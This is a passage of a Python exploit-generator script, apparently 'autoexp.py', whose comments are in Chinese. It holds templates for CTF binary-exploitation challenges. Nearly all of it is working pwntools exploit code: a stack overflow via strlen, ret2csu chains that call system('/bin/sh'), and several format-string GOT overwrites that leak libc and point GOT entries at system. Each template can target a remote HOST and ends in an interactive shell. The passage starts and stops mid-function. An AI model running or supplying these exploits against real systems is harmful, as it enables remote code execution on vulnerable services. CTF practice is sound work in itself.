    return b"A" * pad + p64(TARGET)

def attempt(pad, keep=False):
    io = start()
    try:
        io.sendline(str(FIRST_CHOICE).encode())
        sync(io, PROMPT1)
        io.send(b"A" * FIRST_LEN)
        io.sendline(str(SECOND_CHOICE).encode())
        sync(io, PROMPT2)
        io.send(build(pad))
        io.sendline(str(EXIT_CHOICE).encode())
        if FINAL_NULL:
            io.send(b"\x00")
        sleep(0.2)
        io.sendline(CMD.encode())
        out = io.recvall(timeout=3)
        ok = (b"uid=" in out or b"__PWNED__" in out
              or (SUCCESS and SUCCESS.encode() in out)
              or bool(re.search(rb"(?:flag|CTF|ctfshow|DASCTF)\{{[A-Za-z0-9_!:-]+\}}", out)))
        if ok:
            log.success(f"pad={{pad:#x}} first_len={{FIRST_LEN:#x}}")
        if keep and ok:
            return True, io
        io.close()
        return ok, None
    except Exception as e:
        log.debug(f"attempt failed: {{e!r}}")
        try:
            io.close()
        except Exception:
            pass
        return False, None

def check(keep=False):
    if PAD >= 0:
        pads = [PAD]
    elif STRLEN:
        pads = [SAVED_RIP_OFF - STRLEN]
    else:
        # strlen 越界值未知：从 saved_rip - first_len 向两侧试
        base = SAVED_RIP_OFF - FIRST_LEN
        pads = [base - i for i in range(0, 0x31) if base - i >= 0]
        pads += [base + i for i in range(1, 0x11)]
        pads = list(dict.fromkeys(pads))
    for p in pads:
        ok, fresh = attempt(p, keep=keep)
        print(f"[{{'OK' if ok else '--'}}] pad={{p:#x}}")
        if ok:
            return (p, fresh) if keep else p
    return None

if __name__ == "__main__":
    if HOST:
        r = check(keep=True)
        if r is None:
            sys.exit(1)
        _, io = r
        io.interactive()
    elif os.environ.get("CHECK"):
        r = check()
        if r is not None:
            print("[CHECK-OK]")
        sys.exit(0 if r is not None else 1)
    else:
        r = check(keep=True)
        if r is None:
            log.failure("strlen 追加写失败：检查菜单/提示符/FIRST_LEN/SAVED_RIP_OFF/TARGET")
            sys.exit(1)
        _, io = r
        io.interactive()
'''


RET2CSU_TEMPLATE = r'''#!/usr/bin/env python3
# -*- coding: utf-8 -*-
# 题目：{title} | 类型：ret2csu（无 pop rdi，借 __libc_csu_init） | 架构：{arch}
# 生成：autoexp.py（本地 CHECK 通过后再标 PASS）
# 前提：非 PIE amd64；有 __libc_csu_init 的 pop/call 段；read+system 已导入
# 思路：csu 调 read(0,bss,len) 写入 "/bin/sh" → 再 csu 调 system(bss)
from pwn import *
import os, sys

# ================= 可改参数 =================
BIN = os.path.abspath(os.environ.get("BIN", sys.argv[1] if len(sys.argv) > 1 else {binary_rel!r}))
OFFSET = int(os.environ.get("PADDING", {padding!r}))
POP_CSU = int(os.environ.get("POP_CSU", {pop_csu!r}), 0)
CALL_CSU = int(os.environ.get("CALL_CSU", {call_csu!r}), 0)
READ_GOT = int(os.environ.get("READ_GOT", {read_got!r}), 0)
SYSTEM_GOT = int(os.environ.get("SYSTEM_GOT", {system_got!r}), 0)
BSS = int(os.environ.get("BSS", {bss!r}), 0)
READ_LEN = int(os.environ.get("READ_LEN", {read_len!r}), 0)
CMD = os.environ.get("CMD", {cmd!r})
SUCCESS = os.environ.get("SUCCESS", {success!r})
HOST = os.environ.get("HOST", "")
PORT = int(os.environ.get("PORT", "0"))
# ============================================

context.binary = elf = ELF(BIN, checksec=False)
context.arch = elf.arch
context.log_level = os.environ.get("LOG", "debug")

def start():
    return remote(HOST, PORT) if HOST else process(BIN)

def csu_call(target, r12, r13, r14):
    return flat(
        POP_CSU, 0, 1, r12, r13, r14, target,
        CALL_CSU,
        0, 0, 0, 0, 0, 0, 0,   # add rsp,8 + pop rbx..r15
        word_size=64,
    )

def build(align):
    chain = b""
    if align:
        try:
            r = ROP(elf).find_gadget(["ret"])[0]
        except Exception:
            return None
        chain += p64(r) * align
    chain += csu_call(READ_GOT, 0, BSS, READ_LEN)
    chain += csu_call(SYSTEM_GOT, BSS, 0, 0)
    return b"A" * OFFSET + chain

def attempt(align):
    io = start()
    try:
        payload = build(align)
        if payload is None:
            io.close()
            return False
        io.send(payload)
        sleep(0.3)
        io.send(b"/bin/sh\x00")       # 第二次 csu read 的输入
        sleep(0.2)
        io.sendline(CMD.encode())
        out = io.recvall(timeout=3)
        ok = (b"uid=" in out or b"__PWNED__" in out
              or (SUCCESS and SUCCESS.encode() in out))
        if ok:
            log.success(f"align={{align}}")
        io.close()
        return ok
    except Exception as e:
        log.debug(f"attempt failed: {{e!r}}")
        try:
            io.close()
        except Exception:
            pass
        return False

def check():
    for a in (0, 1, 2):
        ok = attempt(a)
        print(f"[{{'OK' if ok else '--'}}] align={{a}}")
        if ok:
            return a
    return None

if __name__ == "__main__":
    if HOST:
        a = check()
        if a is None:
            sys.exit(1)
        io = start(); io.send(build(a)); io.interactive()
    elif os.environ.get("CHECK"):
        r = check()
        if r is not None:
            print("[CHECK-OK]")
        sys.exit(0 if r is not None else 1)
    else:
        a = check()
        if a is None:
            log.failure("ret2csu 失败：检查 OFFSET / CSU gadget / read/system GOT / 对齐")
            sys.exit(1)
        io = start(); io.send(build(a)); io.interactive()
'''


FMT_WRITE_TEMPLATE = r'''#!/usr/bin/env python3
# -*- coding: utf-8 -*-
# 题目：{title} | 类型：fmt 任意地址写（改全局变量/判断条件） | 架构：{arch}
# 生成：autoexp.py（本地 CHECK 通过后再标 PASS）
# 思路：fmtstr_payload(offset, {{addr: value}}) -> 目标条件成立 -> 程序自己给 shell/flag
from pwn import *
import os, re, sys

# ================= 可改参数 =================
BIN = os.path.abspath(os.environ.get("BIN", sys.argv[1] if len(sys.argv) > 1 else {binary_rel!r}))
WRITE_ADDR = int(str(os.environ.get("WRITE_ADDR", {write_addr!r})), 0)
WRITE_VALUE = int(str(os.environ.get("WRITE_VALUE", {write_value!r})), 0)
FMT_OFFSET = int(os.environ.get("FMT_OFFSET", {fmt_offset!r}))
WRITE_SIZE = os.environ.get("WRITE_SIZE", {write_size!r})
NUMBWRITTEN = int(os.environ.get("NUMBWRITTEN", {numbwritten!r}))
PROMPT = os.environ.get("PROMPT", {prompt!r}).encode()
CMD = os.environ.get("CMD", {cmd!r})
SUCCESS = os.environ.get("SUCCESS", {success!r})
LOADER = os.environ.get("LOADER", {loader!r})
LIBDIR = os.environ.get("LIBDIR", {libdir!r})
HOST = os.environ.get("HOST", "")
PORT = int(os.environ.get("PORT", "0"))
# ============================================

context.binary = elf = ELF(BIN, checksec=False)
context.arch = elf.arch
context.log_level = os.environ.get("LOG", "debug")

def start():
    if HOST:
        return remote(HOST, PORT)
    if LOADER:
        return process([LOADER, "--library-path", LIBDIR, os.path.abspath(BIN)])
    return process(BIN)

def build():
    return fmtstr_payload(
        FMT_OFFSET,
        {{WRITE_ADDR: WRITE_VALUE}},
        write_size=WRITE_SIZE,
        numbwritten=NUMBWRITTEN,
    )

def attempt():
    io = start()
    try:
        if PROMPT:
            try:
                io.recvuntil(PROMPT, timeout=3)
            except Exception:
                pass
        payload = build()
        log.info(f"payload(len={{len(payload)}}) = {{payload!r}}")
        io.sendline(payload)
        sleep(0.3)
        io.sendline(CMD.encode())
        out = io.recvall(timeout=3)
        ok = (b"uid=" in out or b"__PWNED__" in out
              or (SUCCESS and SUCCESS.encode() in out)
              or bool(re.search(rb"(?:flag|CTF|ctfshow|DASCTF)\{{[A-Za-z0-9_!:-]+\}}", out)))
        io.close()
        return ok
    except Exception as e:
        log.failure(f"attempt failed: {{e!r}}")
        try:
            io.close()
        except Exception:
            pass
        return False

def check():
    ok = attempt()
    print(f"[{{'OK' if ok else '--'}}] fmt-write addr={{WRITE_ADDR:#x}} value={{WRITE_VALUE:#x}}")
    return ok

if __name__ == "__main__":
    if HOST:
        if not check():
            sys.exit(1)
        io = start()
        if PROMPT:
            try:
                io.recvuntil(PROMPT, timeout=3)
            except Exception:
                pass
        io.sendline(build())
        io.interactive()
    elif os.environ.get("CHECK"):
        ok = check()
        if ok:
            print("[CHECK-OK]")
        sys.exit(0 if ok else 1)
    else:
        if not check():
            log.failure("fmt-write 失败：检查 FMT_OFFSET / 地址是否含 NUL / write_size")
            sys.exit(1)
        io = start()
        if PROMPT:
            try:
                io.recvuntil(PROMPT, timeout=3)
            except Exception:
                pass
        io.sendline(build())
        io.interactive()
'''


FMT_TWO_STAGE_TEMPLATE = r'''#!/usr/bin/env python3
# -*- coding: utf-8 -*-
# 题目：{title} | 类型：两阶段 GOT 写（puts→main / printf→system） | 架构：{arch}
# 生成：autoexp.py（本地 CHECK 通过后再标 PASS）
# 前提：非 PIE；printf(buf) 在同一进程可多轮；GOT 可写
from pwn import *
import os, re, sys

# ================= 可改参数 =================
BIN = os.path.abspath(os.environ.get("BIN", sys.argv[1] if len(sys.argv) > 1 else {binary_rel!r}))
FMT_OFFSET = int(os.environ.get("FMT_OFFSET", {fmt_offset!r}))
FIRST_GOT_NAME = os.environ.get("FIRST_GOT", {first_got!r})
FIRST_SYM = os.environ.get("FIRST_SYM", {first_sym!r})
SECOND_GOT_NAME = os.environ.get("SECOND_GOT", {second_got!r})
SECOND_SYM = os.environ.get("SECOND_SYM", {second_sym!r})
WRITE_SIZE = os.environ.get("WRITE_SIZE", {write_size!r})
NUMBWRITTEN = int(os.environ.get("NUMBWRITTEN", {numbwritten!r}))
PROMPT = os.environ.get("PROMPT", {prompt!r}).encode()
CMD = os.environ.get("CMD", {cmd!r})
SUCCESS = os.environ.get("SUCCESS", {success!r})
LOADER = os.environ.get("LOADER", {loader!r})
LIBDIR = os.environ.get("LIBDIR", {libdir!r})
HOST = os.environ.get("HOST", "")
PORT = int(os.environ.get("PORT", "0"))
# ============================================

context.binary = elf = ELF(BIN, checksec=False)
context.arch = elf.arch
context.log_level = os.environ.get("LOG", "debug")

def start():
    if HOST:
        return remote(HOST, PORT)
    if LOADER:
        return process([LOADER, "--library-path", LIBDIR, os.path.abspath(BIN)])
    return process(BIN)

def addr(name):
    return elf.plt.get(name) or elf.sym[name]

def sync(io):
    if PROMPT:
        try:
            io.recvuntil(PROMPT, timeout=3)
        except Exception:
            pass

def payload_for(got_name, sym_name):
    return fmtstr_payload(
        FMT_OFFSET,
        {{elf.got[got_name]: addr(sym_name)}},
        write_size=WRITE_SIZE,
        numbwritten=NUMBWRITTEN,
    )

def attempt():
    io = start()
    try:
        sync(io)
        io.sendline(payload_for(FIRST_GOT_NAME, FIRST_SYM))
        sync(io)
        io.sendline(payload_for(SECOND_GOT_NAME, SECOND_SYM))
        sleep(0.3)
        sync(io)
        io.sendline(CMD.encode())
        out = io.recvall(timeout=3)
        ok = (b"uid=" in out or b"__PWNED__" in out
              or (SUCCESS and SUCCESS.encode() in out)
              or bool(re.search(rb"(?:flag|CTF|ctfshow|DASCTF)\{{[A-Za-z0-9_!:-]+\}}", out)))
        if ok:
            log.success(f"two-stage {{FIRST_GOT_NAME}}→{{FIRST_SYM}}, "
                        f"{{SECOND_GOT_NAME}}→{{SECOND_SYM}}")
        io.close()
        return ok
    except Exception as e:
        log.failure(f"attempt failed: {{e!r}}")
        try:
            io.close()
        except Exception:
            pass
        return False

def check():
    ok = attempt()
    print(f"[{{'OK' if ok else '--'}}] fmt-two-stage")
    return ok

if __name__ == "__main__":
    if HOST:
        if not check():
            sys.exit(1)
        io = start()
        sync(io); io.sendline(payload_for(FIRST_GOT_NAME, FIRST_SYM))
        sync(io); io.sendline(payload_for(SECOND_GOT_NAME, SECOND_SYM))
        io.interactive()
    elif os.environ.get("CHECK"):
        ok = check()
        if ok:
            print("[CHECK-OK]")
        sys.exit(0 if ok else 1)
    else:
        if not check():
            log.failure("两阶段 GOT 写失败：检查 FMT_OFFSET / GOT 名称 / 提示符")
            sys.exit(1)
        io = start()
        sync(io); io.sendline(payload_for(FIRST_GOT_NAME, FIRST_SYM))
        sync(io); io.sendline(payload_for(SECOND_GOT_NAME, SECOND_SYM))
        io.interactive()
'''


FMT_MENU_TEMPLATE = r'''#!/usr/bin/env python3
# -*- coding: utf-8 -*-
# 题目：{title} | 类型：菜单 fmt（泄漏 libc → 改 GOT → 触发） | 架构：{arch}
# 生成：autoexp.py（本地 CHECK 通过后再标 PASS）
# 前提：菜单里 1=输入格式串，2=重复/触发；同一进程可多轮
from pwn import *
import os, re, sys

# ================= 可改参数 =================
BIN = os.path.abspath(os.environ.get("BIN", sys.argv[1] if len(sys.argv) > 1 else {binary_rel!r}))
MENU_PROMPT = os.environ.get("MENU_PROMPT", {menu_prompt!r}).encode()
MENU_CHOOSE = os.environ.get("MENU_CHOOSE", {menu_choose!r}).encode()
MENU_TRIGGER = os.environ.get("MENU_TRIGGER", {menu_trigger!r}).encode()
INPUT_PROMPT = os.environ.get("INPUT_PROMPT", {input_prompt!r}).encode()
FMT_OFFSET = int(os.environ.get("FMT_OFFSET", {fmt_offset!r}))
LEAK_FMT = os.environ.get("LEAK_FMT", {leak_fmt!r}).encode()
LEAK_SYM = os.environ.get("LEAK_SYM", {leak_sym!r})
LEAK_ADJUST = int(os.environ.get("LEAK_ADJUST", {leak_adjust!r}))
LIBC_PATH = os.environ.get("LIBC", {libc_path!r})
TARGET_GOT = os.environ.get("TARGET_GOT", {target_got!r})
TARGET_SYM = os.environ.get("TARGET_SYM", {target_sym!r})
SHELL_INPUT = os.environ.get("SHELL_INPUT", {shell_input!r}).encode()
WRITE_SIZE = os.environ.get("WRITE_SIZE", {write_size!r})
NUMBWRITTEN = int(os.environ.get("NUMBWRITTEN", {numbwritten!r}))
CMD = os.environ.get("CMD", {cmd!r})
SUCCESS = os.environ.get("SUCCESS", {success!r})
LOADER = os.environ.get("LOADER", {loader!r})
LIBDIR = os.environ.get("LIBDIR", {libdir!r})
HOST = os.environ.get("HOST", "")
PORT = int(os.environ.get("PORT", "0"))
# ============================================

context.binary = elf = ELF(BIN, checksec=False)
context.arch = elf.arch
context.log_level = os.environ.get("LOG", "debug")
libc = ELF(LIBC_PATH, checksec=False)

def start():
    if HOST:
        return remote(HOST, PORT)
    if LOADER:
        return process([LOADER, "--library-path", LIBDIR, os.path.abspath(BIN)])
    return process(BIN)

def sync_input(io):
    if INPUT_PROMPT:
        try:
            io.recvuntil(INPUT_PROMPT, timeout=3)
        except Exception:
            pass
    else:
        sleep(0.05)

def doformat(io, data, first=False):
    if first:
        io.sendlineafter(MENU_PROMPT, MENU_CHOOSE)
    else:
        io.sendline(MENU_CHOOSE)
    sync_input(io)
    io.sendline(data)
    io.sendlineafter(MENU_PROMPT, MENU_TRIGGER)
    try:
        return io.recvuntil(MENU_PROMPT, timeout=2)
    except Exception:
        return b""

def attempt(keep=False):
    io = start()
    try:
        out = doformat(io, LEAK_FMT, first=True)
        vals = re.findall(rb"0x[0-9a-fA-F]+", out or b"")
        if not vals:
            log.failure(f"没读到泄漏: {{out!r}}")
            io.close()
            return False
        leak = int(vals[0], 16)
        base = leak - LEAK_ADJUST - libc.sym[LEAK_SYM]
        if base & 0xfff:
            log.failure(f"libc base 不是页对齐: leak={{leak:#x}} base={{base:#x}}")
            io.close()
            return False
        target = base + libc.sym[TARGET_SYM]
        got = elf.got[TARGET_GOT]
        payload = fmtstr_payload(
            FMT_OFFSET, {{got: target}},
            write_size=WRITE_SIZE, numbwritten=NUMBWRITTEN,
        )
        log.info(f"leak={{leak:#x}} base={{base:#x}} "
                 f"{{TARGET_GOT}}@{{got:#x}} -> {{target:#x}}")
        doformat(io, payload, first=False)
        doformat(io, SHELL_INPUT, first=False)
        sleep(0.3)
        io.sendline(CMD.encode())
        out = io.recvall(timeout=3)
        ok = (b"uid=" in out or b"__PWNED__" in out
              or (SUCCESS and SUCCESS.encode() in out)
              or bool(re.search(rb"(?:flag|CTF|ctfshow|DASCTF)\{{[A-Za-z0-9_!:-]+\}}", out)))
        if ok:
            log.success(f"base={{base:#x}}")
        if keep and ok:
            return io
        io.close()
        return ok
    except Exception as e:
        log.failure(f"attempt failed: {{e!r}}")
        try:
            io.close()
        except Exception:
            pass
        return False

def check(keep=False):
    ok = attempt(keep=keep)
    print(f"[{{'OK' if ok else '--'}}] fmt-menu")
    return ok

if __name__ == "__main__":
    if HOST:
        io = check(keep=True)
        if not io:
            sys.exit(1)
        io.interactive()
    elif os.environ.get("CHECK"):
        ok = check()
        if ok:
            print("[CHECK-OK]")
        sys.exit(0 if ok else 1)
    else:
        io = check(keep=True)
        if not io:
            log.failure("菜单 fmt 失败：检查 MENU_PROMPT/CHOOSE/TRIGGER、LEAK_FMT、LIBC")
            sys.exit(1)
        io.interactive()
'''


FMT_BYTEWISE_TEMPLATE = r'''#!/usr/bin/env python3
# -*- coding: utf-8 -*-
# 题目：{title} | 类型：fmt 逐字节/半字 GOT+栈 | 架构：{arch}
# 生成：autoexp.py（本地 CHECK 通过后再标 PASS）
# 样板：hitcontraining_playfmt（%15$p == __libc_start_main+247，%6$p == rbp+0x10）
from pwn import *
import os, re, sys

# ================= 可改参数 =================
BIN = os.path.abspath(os.environ.get("BIN", sys.argv[1] if len(sys.argv) > 1 else {binary_rel!r}))
LEAK_FMT = os.environ.get("LEAK_FMT", {leak_fmt!r}).encode()
LIBC_SYM = os.environ.get("LIBC_SYM", {libc_sym!r})
LIBC_ADJUST = int(os.environ.get("LIBC_ADJUST", {libc_adjust!r}))
STACK_ADJUST = int(os.environ.get("STACK_ADJUST", {stack_adjust!r}))
LIBC_PATH = os.environ.get("LIBC", {libc_path!r})
TARGET_GOT = os.environ.get("TARGET_GOT", {target_got!r})
TARGET_SYM = os.environ.get("TARGET_SYM", {target_sym!r})
PTR_IDX1 = int(os.environ.get("PTR_IDX1", {ptr_idx1!r}))
PTR_IDX2 = int(os.environ.get("PTR_IDX2", {ptr_idx2!r}))
HALF_BASE = int(os.environ.get("HALF_BASE", {half_base!r}))
MARKER = os.environ.get("MARKER", {marker!r}).encode()
SHELL_INPUT = os.environ.get("SHELL_INPUT", {shell_input!r}).encode()
CMD = os.environ.get("CMD", {cmd!r})
SUCCESS = os.environ.get("SUCCESS", {success!r})
PROMPT = os.environ.get("PROMPT", {prompt!r}).encode()
LOADER = os.environ.get("LOADER", {loader!r})
LIBDIR = os.environ.get("LIBDIR", {libdir!r})
HOST = os.environ.get("HOST", "")
PORT = int(os.environ.get("PORT", "0"))
# ============================================

context.binary = elf = ELF(BIN, checksec=False)
context.arch = elf.arch
context.log_level = os.environ.get("LOG", "debug")
libc = ELF(LIBC_PATH, checksec=False)

def start():
    if HOST:
        return remote(HOST, PORT)
    if LOADER:
        return process([LOADER, "--library-path", LIBDIR, os.path.abspath(BIN)])
    return process(BIN)

def send(io, payload):
    io.sendline(payload)
    try:
        return io.recvuntil(MARKER, timeout=2)
    except Exception:
        return b""

def attempt(keep=False):
    io = start()
    try:
        if PROMPT:
            try:
                io.recvuntil(PROMPT, timeout=3)
            except Exception:
                pass
        else:
            sleep(0.2)
            try:
                io.recv(timeout=0.2)
            except Exception:
                pass
        io.sendline(LEAK_FMT)
        try:
            line = io.recvline(timeout=2)
        except Exception:
            line = b""
        vals = re.findall(rb"0x[0-9a-fA-F]+", line or b"")
        if len(vals) < 2:
            log.failure(f"泄漏不足: {{line!r}}")
            io.close()
            return False
        libc_leak = int(vals[0], 16)
        stack_leak = int(vals[1], 16)
        base = libc_leak - LIBC_ADJUST - libc.sym[LIBC_SYM]
        if base & 0xfff:
            log.failure(f"libc base 不是页对齐: {{base:#x}}")
            io.close()
            return False
        rbp = stack_leak - STACK_ADJUST
        system = base + libc.sym[TARGET_SYM]
        got = elf.got[TARGET_GOT]
        log.info(f"libc={{base:#x}} rbp={{rbp:#x}} system={{system:#x}} got={{got:#x}}")

        send(io, ("%%%dc%%%d$hn" % ((rbp - 4) & 0xffff, PTR_IDX1)).encode() + MARKER)
        send(io, ("%%%dc%%%d$hn" % (got & 0xffff, PTR_IDX2)).encode() + MARKER)
        send(io, ("%%%dc%%%d$hn" % ((rbp + 4) & 0xffff, PTR_IDX1)).encode() + MARKER)
        send(io, ("%%%dc%%%d$hn" % ((got + 2) & 0xffff, PTR_IDX2)).encode() + MARKER)

        low = system & 0xffff
        high = (system >> 16) & 0xffff
        first_low = low <= high
        first_val = low if first_low else high
        second_val = high if first_low else low
        first_arg = HALF_BASE if first_low else HALF_BASE + 2
        second_arg = HALF_BASE + 2 if first_low else HALF_BASE
        payload = ("%%%dc%%%d$hn%%%dc%%%d$hn" % (
            first_val, first_arg, second_val - first_val, second_arg
        )).encode() + MARKER
        log.info(f"half payload={{payload!r}}")
        send(io, payload)

        io.sendline(SHELL_INPUT)
        sleep(0.3)
        io.sendline(CMD.encode())
        out = io.recvall(timeout=3)
        ok = (b"uid=" in out or b"__PWNED__" in out
              or (SUCCESS and SUCCESS.encode() in out)
              or bool(re.search(rb"(?:flag|CTF|ctfshow|DASCTF)\{{[A-Za-z0-9_!:-]+\}}", out)))
        if ok:
            log.success(f"base={{base:#x}}")
        if keep and ok:
            return io
        io.close()
        return ok
    except Exception as e:
        log.failure(f"attempt failed: {{e!r}}")
        try:
            io.close()
        except Exception:
            pass
        return False

def check(keep=False):
    ok = attempt(keep=keep)
    print(f"[{{'OK' if ok else '--'}}] fmt-bytewise")
    return ok

if __name__ == "__main__":
    if HOST:
        io = check(keep=True)
        if not io:
            sys.exit(1)
        io.interactive()
    elif os.environ.get("CHECK"):
        ok = check()
        if ok:
            print("[CHECK-OK]")
        sys.exit(0 if ok else 1)
    else:
        io = check(keep=True)
        if not io:
            log.failure("逐字节 fmt 失败：检查 LEAK_FMT/LIBC/PTR_IDX/HALF_BASE")
            sys.exit(1)
        io.interactive()
'''


FMT_ONE_SHOT_TEMPLATE = r'''#!/usr/bin/env python3
# -*- coding: utf-8 -*-
# 题目：{title} | 类型：一行双写 / 双 token fmt | 架构：{arch}
# 生成：autoexp.py（本地 CHECK 通过后再标 PASS）
# 样板：xman_2019_format（strtok("|") 拆成两个 printf token）
from pwn import *
import os, re, sys

# ================= 可改参数 =================
BIN = os.path.abspath(os.environ.get("BIN", sys.argv[1] if len(sys.argv) > 1 else {binary_rel!r}))
TOKEN1 = os.environ.get("TOKEN1", {token1!r}).encode()
TOKEN2 = os.environ.get("TOKEN2", {token2!r}).encode()
SEP = os.environ.get("SEP", {sep!r}).encode()
PROMPT = os.environ.get("PROMPT", {prompt!r}).encode()
CMD = os.environ.get("CMD", {cmd!r})
SUCCESS = os.environ.get("SUCCESS", {success!r})
TRIES = int(os.environ.get("TRIES", {tries!r}))
LOADER = os.environ.get("LOADER", {loader!r})
LIBDIR = os.environ.get("LIBDIR", {libdir!r})
HOST = os.environ.get("HOST", "")
PORT = int(os.environ.get("PORT", "0"))
# ============================================

context.binary = elf = ELF(BIN, checksec=False)
context.arch = elf.arch
context.log_level = os.environ.get("LOG", "debug")

def start():
    if HOST:
        return remote(HOST, PORT)
    if LOADER:
        return process([LOADER, "--library-path", LIBDIR, os.path.abspath(BIN)])
    return process(BIN)

def attempt(keep=False):
    io = start()
    try:
        if PROMPT:
            try:
                io.recvuntil(PROMPT, timeout=3)
            except Exception:
                pass
        else:
            sleep(0.1)
            try:
                io.recv(timeout=0.2)
            except Exception:
                pass
        io.sendline(TOKEN1 + SEP + TOKEN2)
        sleep(0.1)
        io.sendline(CMD.encode())
        out = io.recvall(timeout=3)
        ok = (b"uid=" in out or b"__PWNED__" in out
              or (SUCCESS and SUCCESS.encode() in out)
              or bool(re.search(rb"(?:flag|CTF|ctfshow|DASCTF)\{{[A-Za-z0-9_!:-]+\}}", out)))
        if keep and ok:
            return io
        io.close()
        return ok
    except Exception as e:
        log.failure(f"attempt failed: {{e!r}}")
        try:
            io.close()
        except Exception:
            pass
        return False

def check(keep=False):
    for i in range(TRIES):
        r = attempt(keep=keep)
        ok = bool(r)
        print(f"[{{'OK' if ok else '--'}}] try={{i}}")
        if ok:
            return r if keep else True
    return False

if __name__ == "__main__":
    if HOST:
        io = check(keep=True)
        if not io:
            sys.exit(1)
        io.interactive()
    elif os.environ.get("CHECK"):
        ok = check()
        if ok:
            print("[CHECK-OK]")
        sys.exit(0 if ok else 1)
    else:
        io = check(keep=True)
        if not io:
            log.failure("一行双写失败：检查 TOKEN1/TOKEN2/SEP/PROMPT")
            sys.exit(1)
        io.interactive()
'''


FMT_LOGIN_TEMPLATE = r'''#!/usr/bin/env python3
# -*- coding: utf-8 -*-
# 题目：{title} | 类型：登录 + 逐字节 GOT/栈 | 架构：{arch}
# 样板：SWPUCTF_2019_login（%15$p 泄漏 __libc_start_main+241，%6$p 泄漏 rbp+0x10）
from pwn import *
import os, re, sys

# ================= 可改参数 =================
BIN = os.path.abspath(os.environ.get("BIN", sys.argv[1] if len(sys.argv) > 1 else {binary_rel!r}))
NAME_PROMPT = os.environ.get("NAME_PROMPT", {name_prompt!r}).encode()
PASS_PROMPT = os.environ.get("PASS_PROMPT", {pass_prompt!r}).encode()
AGAIN_PROMPT = os.environ.get("AGAIN_PROMPT", {again_prompt!r}).encode()
LEAK_PREFIX = os.environ.get("LEAK_PREFIX", {leak_prefix!r}).encode()
LEAK_FMT = os.environ.get("LEAK_FMT", {leak_fmt!r}).encode()
STACK_FMT = os.environ.get("STACK_FMT", {stack_fmt!r}).encode()
LIBC_SYM = os.environ.get("LIBC_SYM", {libc_sym!r})
LIBC_ADJUST = int(os.environ.get("LIBC_ADJUST", {libc_adjust!r}))
STACK_ADJUST = int(os.environ.get("STACK_ADJUST", {stack_adjust!r}))
LIBC_PATH = os.environ.get("LIBC", {libc_path!r})
TARGET_GOT = os.environ.get("TARGET_GOT", {target_got!r})
TARGET_SYM = os.environ.get("TARGET_SYM", {target_sym!r})
PTR_IDX1 = int(os.environ.get("PTR_IDX1", {ptr_idx1!r}))
PTR_IDX2 = int(os.environ.get("PTR_IDX2", {ptr_idx2!r}))
BYTE_BASE = int(os.environ.get("BYTE_BASE", {byte_base!r}))
SHELL_INPUT = os.environ.get("SHELL_INPUT", {shell_input!r}).encode()
CMD = os.environ.get("CMD", {cmd!r})
SUCCESS = os.environ.get("SUCCESS", {success!r})
LOADER = os.environ.get("LOADER", {loader!r})
LIBDIR = os.environ.get("LIBDIR", {libdir!r})
HOST = os.environ.get("HOST", "")
PORT = int(os.environ.get("PORT", "0"))
# ============================================

context.binary = elf = ELF(BIN, checksec=False)
context.arch = elf.arch
context.log_level = os.environ.get("LOG", "debug")
libc = ELF(LIBC_PATH, checksec=False)

def start():
    if HOST:
        return remote(HOST, PORT)
    if LOADER:
        return process([LOADER, "--library-path", LIBDIR, os.path.abspath(BIN)])
    return process(BIN)

def get_leak(io, fmt, first=False):
    if first:
        io.sendlineafter(PASS_PROMPT, fmt)
    else:
        io.sendlineafter(AGAIN_PROMPT, fmt)
    try:
        io.recvuntil(LEAK_PREFIX, timeout=3)
        data = io.recv(10, timeout=2)
    except Exception:
        data = b""
    m = re.search(rb"0x[0-9a-fA-F]+", data or b"")
    return int(m.group(0), 16) if m else None

def attempt(keep=False):
    io = start()
    try:
        io.sendlineafter(NAME_PROMPT, b"qwq")
        leak = get_leak(io, LEAK_FMT, first=True)
        if leak is None:
            log.failure("没读到 libc 泄漏")
            io.close(); return False
        base = leak - LIBC_ADJUST - libc.sym[LIBC_SYM]
        if base & 0xfff:
            log.failure(f"libc base 不是页对齐: {{base:#x}}")
            io.close(); return False
        stack_leak = get_leak(io, STACK_FMT, first=False)
        if stack_leak is None:
            log.failure("没读到栈泄漏")
            io.close(); return False
        ebp = stack_leak - STACK_ADJUST
        system = base + libc.sym[TARGET_SYM]
        got = elf.got[TARGET_GOT]
        log.info(f"base={{base:#x}} ebp={{ebp:#x}} system={{system:#x}} got={{got:#x}}")

        setup = [
            ("%%%dc%%%d$hhn" % ((ebp + 4) & 0xff, PTR_IDX1)).encode(),
            ("%%%dc%%%d$hhn" % (got & 0xff, PTR_IDX2)).encode(),
            ("%%%dc%%%d$hhn" % ((ebp + 5) & 0xff, PTR_IDX1)).encode(),
            ("%%%dc%%%d$hhn" % ((got & 0xff00) >> 8, PTR_IDX2)).encode(),
            ("%%%dc%%%d$hhn" % ((ebp + 8) & 0xff, PTR_IDX1)).encode(),
            ("%%%dc%%%d$hhn" % ((got + 1) & 0xff, PTR_IDX2)).encode(),
            ("%%%dc%%%d$hhn" % ((ebp + 9) & 0xff, PTR_IDX1)).encode(),
            ("%%%dc%%%d$hhn" % (((got + 1) & 0xff00) >> 8, PTR_IDX2)).encode(),
            ("%%%dc%%%d$hhn" % ((ebp + 12) & 0xff, PTR_IDX1)).encode(),
            ("%%%dc%%%d$hhn" % ((got + 2) & 0xff, PTR_IDX2)).encode(),
        ]
        for p in setup:
            io.sendlineafter(AGAIN_PROMPT, p)

        b = [system & 0xff, (system & 0xff00) >> 8, (system & 0xff0000) >> 16]
        # 按值排序但用原始下标定位：system 低 3 字节有重复值时 index() 会错位；
        # 差值为 0 时要印 256 个字符（%0c 也会印 1 个字符，写出的值会大 1）
        order = sorted(range(3), key=lambda i: b[i])
        v0, v1, v2 = b[order[0]], b[order[1]], b[order[2]]
        d0 = v0 if v0 else 256
        d1 = (v1 - v0) % 256 or 256
        d2 = (v2 - v1) % 256 or 256
        payload = ("%%%dc%%%d$hhn%%%dc%%%d$hhn%%%dc%%%d$hhn" % (
            d0, order[0] + BYTE_BASE,
            d1, order[1] + BYTE_BASE,
            d2, order[2] + BYTE_BASE,
        )).encode()
        log.info(f"final={{payload!r}}")
        io.sendlineafter(AGAIN_PROMPT, payload)
        io.sendlineafter(AGAIN_PROMPT, SHELL_INPUT)
        sleep(0.3)
        io.sendline(CMD.encode())
        out = io.recvall(timeout=3)
        ok = (b"uid=" in out or b"__PWNED__" in out
              or (SUCCESS and SUCCESS.encode() in out)
              or bool(re.search(rb"(?:flag|CTF|ctfshow|DASCTF)\{{[A-Za-z0-9_!:-]+\}}", out)))
        if ok:
            log.success(f"base={{base:#x}}")
        if keep and ok:
            return io
        io.close()
